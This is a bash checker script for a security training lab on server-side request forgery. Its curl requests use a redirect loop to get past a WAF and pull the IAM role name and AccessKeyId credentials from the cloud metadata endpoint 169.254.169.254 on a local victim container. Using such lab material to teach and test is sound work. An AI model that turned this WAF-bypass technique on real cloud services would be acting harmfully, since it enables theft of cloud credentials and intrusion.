#!/usr/bin/env bash
VICTIM="http://localhost:5003"
# Dùng hostname Docker, không dùng localhost (WAF block localhost)
REDIR="http://redirect-server:5000"
GREEN="\033[0;32m"; RED="\033[0;31m"; YELLOW="\033[1;33m"; NC="\033[0m"
pass() { echo -e "${GREEN}[PASS]${NC} $1"; }
fail() { echo -e "${RED}[FAIL]${NC} $1"; }
info() { echo -e "${YELLOW}[INFO]${NC} $1"; }

echo ""
echo "===== Lab 03: SSRF via Redirect Loop ====="

info "Health check"
curl -s $VICTIM/health | grep -q "ok" && pass "Victim up" || fail "Victim down"

echo ""
info "CP1: WAF block direct access"
OUT=$(curl -s "$VICTIM/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/")
echo "$OUT" | grep -q "Forbidden" && pass "CP1 PASS" || fail "CP1 FAIL: $OUT"

echo ""
info "CP2: Loop → leak role name"
OUT=$(curl -s -G "$VICTIM/fetch" \
  --data-urlencode "url=$REDIR/loop?count=0&target=/iam/security-credentials/")
echo "$OUT" | grep -qi "lab-role" && pass "CP2 PASS: role name leaked" || fail "CP2 FAIL: $OUT"

echo ""
info "CP3: Loop → leak credentials"
OUT=$(curl -s -G "$VICTIM/fetch" \
  --data-urlencode "url=$REDIR/loop?count=0&target=/iam/security-credentials/lab-role")
echo "$OUT" | grep -qi "AccessKeyId" && pass "CP3 PASS: credentials leaked" || fail "CP3 FAIL: $OUT"

echo ""
echo "===== Done ====="